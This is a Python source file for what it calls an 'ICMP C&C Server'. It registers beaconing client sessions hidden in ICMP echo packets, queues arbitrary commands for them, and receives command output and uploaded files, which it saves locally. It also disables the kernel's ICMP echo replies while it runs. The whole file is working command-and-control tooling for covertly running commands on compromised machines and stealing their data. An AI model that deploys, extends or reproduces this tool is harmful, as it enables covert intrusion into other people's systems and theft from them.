# === Imports ===
import os
from base64 import b64decode
from collections import defaultdict
from signal import SIGINT, signal
from threading import Lock, Thread
from time import sleep, time
from typing import Dict, List, Optional, Tuple

# === Own modules ===
from config import LISTEN_INTERFACE, SESSION_TIMEOUT
from protocol import (Flags, ICMPSniffer, PacketReassembler, create_icmp_reply,
                      get_packet_info, is_icmp_echo_request, pack_data,
                      send_icmp_packet, unpack_data)


# === Small helpers ===
def _unique_path(dirpath: str, filename: str) -> str:
    """Return a non-colliding filepath by suffixing _N if needed."""
    base, ext = os.path.splitext(filename)
    path = os.path.join(dirpath, filename)
    n = 1
    while os.path.exists(path):
        path = os.path.join(dirpath, f"{base}_{n}{ext}")
        n += 1
    return path


def _read_text(path: str) -> str:
    """Read a small text file and return its content stripped."""
    with open(path, "r") as f:
        return f.read().strip()


def _write_text(path: str, content: str) -> None:
    """Write text content to a file (overwrite)."""
    with open(path, "w") as f:
        f.write(content)


# === ICMPServer class ===
class ICMPServer:
    """ICMP C2 server: registers clients, receives output/files, and sends commands."""

    def __init__(self) -> None:
        # Sessions & commands
        self.sessions: Dict[int, Dict[str, float | str]] = {}      # sid -> {"ip": str, "last_seen": ts}
        self.command_queue: Dict[int, List[str]] = defaultdict(list)

        # Reassembly & sniffer
        self.reassembler = PacketReassembler()
        self.sniffer = ICMPSniffer(interface=LISTEN_INTERFACE)

        # State
        self.running: bool = False
        self.next_session_id: int = 1

        # Locks
        self.sessions_lock = Lock()
        self.command_queue_lock = Lock()

        # Hook packet handler
        self.sniffer.add_handler(self.packet_handler)

    # ----- lifecycle -----
    def start_listener(self) -> None:
        """Start the ICMP listener (blocking until stop)."""
        print("[+] Starting ICMP server...")
        self.running = True

        Thread(target=self._cleanup_loop, daemon=True).start()
        print("[+] Server listening for ICMP packets...")

        try:
            self.sniffer.start_sniffing()  # blocks until stop()
        except KeyboardInterrupt:
            print("\n[!] Server interrupted by user...")
        except Exception as e:
            print(f"[!] Server error: {e}")
        finally:
            self.stop()
            print("[+] Server listener stopped")

    def stop(self) -> None:
        """Gracefully stop the server."""
        print("[!] Stopping server...")
        self.running = False
        self.sniffer.stop()

    # ----- packet path -----
    def packet_handler(self, packet) -> None:
        """Handle incoming ICMP Echo Requests carrying our protocol payload."""
        try:
            if not is_icmp_echo_request(packet):
                return

            info = get_packet_info(packet)
            if not info or not info["payload"]:
                return

            src_ip = info["src_ip"]
            icmp_id, icmp_seq = info["icmp_id"], info["icmp_seq"]

            proto = unpack_data(info["payload"])
            if not proto:
                return

            sid, seq, flg, data = proto
            print(f"[+] Packet from {src_ip}: session={sid}, seq={seq}, flags={flg}, data={data[:20]}")

            # Registration (new or reconnect)
            is_reg = bool(flg & Flags.REGISTRATION)
            if ((is_reg) and sid == 0) or (
                isinstance(data, (bytes, bytearray)) and data.startswith(b"BEACON") and sid not in self.sessions
            ):
                new_sid = self._register_client(src_ip)
                reg_flags = Flags.REGISTRATION | Flags.END
                self._send_response(src_ip, new_sid, 0, reg_flags, f"SESSION_ID:{new_sid}", icmp_id,icmp_seq)
                return

            # Mark activity
            with self.sessions_lock:
                if sid in self.sessions:
                    self.sessions[sid]["last_seen"] = time()

            # Reassembly: handle payload (command output / file transfer)
            if not is_reg:
                full = self.reassembler.add_fragment(sid, seq, flg, data)
                if full is not None:
                    # Handle file transfer vs. normal output
                    msg = full if isinstance(full, str) else (full.decode("utf-8", "ignore"))
                    if msg.startswith("FILE_TRANSFER:"):
                        self._handle_file_transfer(sid, msg)
                        return
                    print(f"[+] Complete output from session {sid}:")
                    print(f"    {msg[:600]}..." if len(msg) > 600 else f"    {msg}")

            # Respond with queued command or heartbeat
            with self.command_queue_lock:
                if sid in self.command_queue and self.command_queue[sid]:
                    cmd = self.command_queue[sid].pop(0)
                    self._send_response(src_ip, sid, 0, 0, cmd, icmp_id, icmp_seq)
                else:
                    self._send_response(src_ip, sid, 0, 0, "HEARTBEAT", icmp_id, icmp_seq)

        except Exception as e:
            print(f"[-] Error handling packet: {e}")

    # ----- higher-level handlers -----
    def _handle_file_transfer(self, sid: int, file_msg: str) -> None:
        """Handle 'FILE_TRANSFER:filename:size:base64data' message."""
        try:
            parts = file_msg.split(":", 3)
            if len(parts) != 4:
                print(f"[-] Invalid file transfer format from session {sid}")
                return

            _, fname, fsize, b64 = parts
            print(f"[+] Receiving file from session {sid}: {fname} ({fsize} bytes)")

            try:
                data = b64decode(b64)
            except Exception as e:
                print(f"[-] Error decoding file data: {e}")
                return

            dst_dir = "downloads"
            os.makedirs(dst_dir, exist_ok=True)
            path = _unique_path(dst_dir, fname)

            with open(path, "wb") as f:
                f.write(data)

            actual = len(data)
            print(f"[+] File saved as: {path}")
            print(f"[+] File size: {actual} bytes (expected: {fsize})")
            if str(actual) != fsize:
                print("[!] Warning: File size mismatch!")

        except Exception as e:
            print(f"[-] Error handling file transfer from session {sid}: {e}")

    def _register_client(self, ip: str) -> int:
        """Register a new client and assign session ID."""
        sid = self.next_session_id
        self.next_session_id += 1
        with self.sessions_lock:
            self.sessions[sid] = {"ip": ip, "last_seen": time()}
        print(f"[+] Registered new client {ip} with session ID {sid}")
        return sid

    # ----- response -----
    def _send_response(self, dst_ip: str, sid: int, seq: int, flg: int, data: str | bytes, icmp_id: int, icmp_seq: int):
        """Send ICMP Echo Reply embedding our packed payload."""
        try:
            payload = pack_data(sid, seq, flg, data)
            packet = create_icmp_reply(dst_ip, icmp_id, icmp_seq, payload)
            send_icmp_packet(packet)
        except Exception as e:
            print(f"[-] Error sending response to {dst_ip}: {e}")

    # ----- CLI API -----
    def queue_command(self, sid: int, cmd_str: str) -> bool:
        """Queue a command for a specific session."""
        with self.sessions_lock:
            if sid not in self.sessions:
                print(f"[-] Session {sid} not found")
                return False
        with self.command_queue_lock:
            self.command_queue[sid].append(cmd_str)
        print(f"[+] Queued command for session {sid}: {cmd_str}")
        return True

    def list_sessions(self) -> None:
        """Print all active sessions (age + queued commands)."""
        print("\n=== Active Sessions ===")
        with self.sessions_lock:
            if not self.sessions:
                print("No active sessions")
                return
            snapshot = dict(self.sessions)
        with self.command_queue_lock:
            for sid, info in snapshot.items():
                age = time() - info["last_seen"]
                queued = len(self.command_queue[sid])
                print(f"Session {sid}: {info['ip']}, last seen {age:.1f}s ago, {queued} queued commands")

    # ----- maintenance -----
    def _cleanup_loop(self) -> None:
        """Periodic cleanup of expired sessions + reassembler."""
        while self.running:
            try:
                now = time()
                expired: List[int] = []
                with self.sessions_lock:
                    for sid, info in self.sessions.items():
                        if now - info["last_seen"] > SESSION_TIMEOUT:
                            expired.append(sid)

                if expired:
                    with self.sessions_lock, self.command_queue_lock:
                        for sid in expired:
                            if sid in self.sessions:
                                print(f"[!] Session {sid} expired")
                                del self.sessions[sid]
                            if sid in self.command_queue:
                                del self.command_queue[sid]

                self.reassembler.cleanup_expired()
                sleep(60)  # run every minute
            except Exception as e:
                print(f"[-] Cleanup error: {e}")


# ---------- signal / main ----------
server_instance: Optional[ICMPServer] = None


def _signal_handler(signum, frame) -> None:
    """Handle Ctrl+C gracefully."""
    print("\n[!] Interrupt signal received...")
    if server_instance:
        server_instance.stop()
    exit(0)


def main() -> None:
    """Entrypoint: start sniffer thread, CLI, and manage kernel echo replies."""
    global server_instance
    print("=== ICMP C&C Server ===")
    print("Note: This requires root privileges to sniff and send raw packets\n")

    signal(SIGINT, _signal_handler)

    # Temporarily disable kernel ICMP echo replies
    path = "/proc/sys/net/ipv4/icmp_echo_ignore_all"
    original_value = ""
    try:
        original_value = _read_text(path)
        if original_value != "1":
            print("[!] Temporarily disabling kernel ICMP echo replies (setting to 1)...")
            _write_text(path, "1")
    except Exception as e:
        print(f"[-] Could not modify ICMP echo settings. Please run as root. Error: {e}")

    server_instance = ICMPServer()

    # Start server in a background thread
    t = Thread(target=server_instance.start_listener, daemon=True)
    t.start()

    # Give server time to start
    try:
        print("[+] Waiting for server to initialize...")
        sleep(1)
    except KeyboardInterrupt:
        print("\n[!] Interrupted during startup, shutting down...")
        server_instance.stop()
        return

    print("Commands:")
    print("  list                    - List active sessions")
    print("  cmd <session> <cmd>     - Send command to session")
    print("  upload <session> <file> - Request file from client")
    print("  quit                    - Shutdown server\n")

    try:
        while server_instance.running and t.is_alive():
            try:
                line = input("> ").strip()
                if not line:
                    continue

                parts = line.split(" ", 2)
                cmd = parts[0].lower()

                if cmd in {"quit", "exit", "q"}:
                    break
                if cmd == "list":
                    server_instance.list_sessions()
                elif cmd == "cmd" and len(parts) >= 3:
                    try:
                        sid = int(parts[1])
                    except ValueError:
                        print("[-] Invalid session ID")
                        continue
                    server_instance.queue_command(sid, parts[2])
                elif cmd == "upload" and len(parts) >= 3:
                    try:
                        sid = int(parts[1])
                    except ValueError:
                        print("[-] Invalid session ID")
                        continue
                    fp = parts[2]
                    server_instance.queue_command(sid, f"upload {fp}")
                    print(f"[+] Requested file '{fp}' from session {sid}")
                elif cmd == "help":
                    print("Commands: list, cmd <session> <command>, upload <session> <file>, quit")
                else:
                    print("[-] Unknown command. Type 'help' for available commands.")
            except (KeyboardInterrupt, EOFError):
                print("\n[!] Interrupt/EOF received...")
                break
            except Exception as e:
                print(f"[-] Command error: {e}")
    finally:
        print("[!] Shutting down server...")
        server_instance.stop()
        if original_value:
            print(f"[!] Restoring kernel ICMP echo replies to original value ({original_value})...")
            try:
                _write_text(path, original_value)
            except Exception as e:
                print(f"[-] Failed to restore ICMP echo setting: {e}")
        print("[!] Server shutdown complete")


if __name__ == "__main__":
    # Root is required for raw ICMP operations
    if os.geteuid() != 0:
        print("[-] This script requires root privileges to send/receive raw ICMP packets")
        print("    Run with: sudo python3 server.py")
        exit(1)
    main()
